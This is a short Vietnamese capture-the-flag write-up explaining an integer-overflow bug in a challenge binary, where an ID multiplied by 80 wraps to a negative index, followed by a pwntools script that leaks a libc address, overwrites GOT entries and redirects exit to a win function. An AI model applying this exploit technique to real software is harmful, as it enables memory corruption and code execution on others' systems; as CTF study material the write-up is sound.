# Phân tích code

<img width="877" height="402" alt="image" src="https://github.com/user-attachments/assets/6b1b6b2f-4e53-4e97-a219-463a9a331b64" />

chương trình này giống bài [easy](https://github.com/hongphatnguyen111991-coder/pwn/blob/main/challenge/recruitment26/easy.md). Tuy nhiên ở hàm `input_player` có thêm lớp kiểm duyệt để chặn việc nhập số lớn hơn `0x333333333333332`.

Tuy nhiên nếu ta nhìn xuống bên dưới thì chương trình truy cập `user` qua ID*80. Tức ta vẫn tạo ra được số đủ lớn để bị *int overflow*.

Nếu nhập 0x333333333333332 sau đó lấy 0x333333333333332*80 thì là được -176 (signed). Cũng gần với index mà ta dùng tỏng bài trước là users-160.
Tận dụng script bài trước và chèn thêm vào payload đủ dữ liệu rồi ghi đè exit ret2win để lấy shellcode.

# Script python

    #!/usr/bin/env python3
    from pwn import *
    context.binary=exe=ELF('./test_patched',checksec=False)
    libc=ELF('./libc.so.6')
    
    p=process(exe.path)
    
    p.sendafter(b'First, create a user.',b'zyan')
    p.sendlineafter(b'Input your choice:',b'2')
    p.sendlineafter(b'Input id to view: ',b'-2')
    p.recvuntil(b'Name: ')
    libc_leak=u64(p.recv(6)+b'\x00\x00')
    libc.address=libc_leak-0x606f0
    print(hex(libc_leak))
    
    one_gadget=libc.address+0xebc41
    
    payload=p64(libc.sym['setbuf'])
    payload+=p64(libc.sym['system'])
    payload+=p64(libc.sym['printf'])
    payload+=p64(libc.sym['memset'])
    payload+=p64(libc.sym['read'])
    payload+=p64(libc.sym['fopen'])
    payload+=p64(libc.sym['perror'])
    payload+=p64(libc.sym['__isoc99_scanf'])
    payload+=p64(exe.sym['win'])
    
    p.sendlineafter(b'Input your choice:',b'1')
    p.sendlineafter(b'id',str(0x333333333333331).encode())
    p.sendafter(b'name',payload)
    
    p.sendlineafter(b'Input your choice:',b'4')
    
    p.interactive()
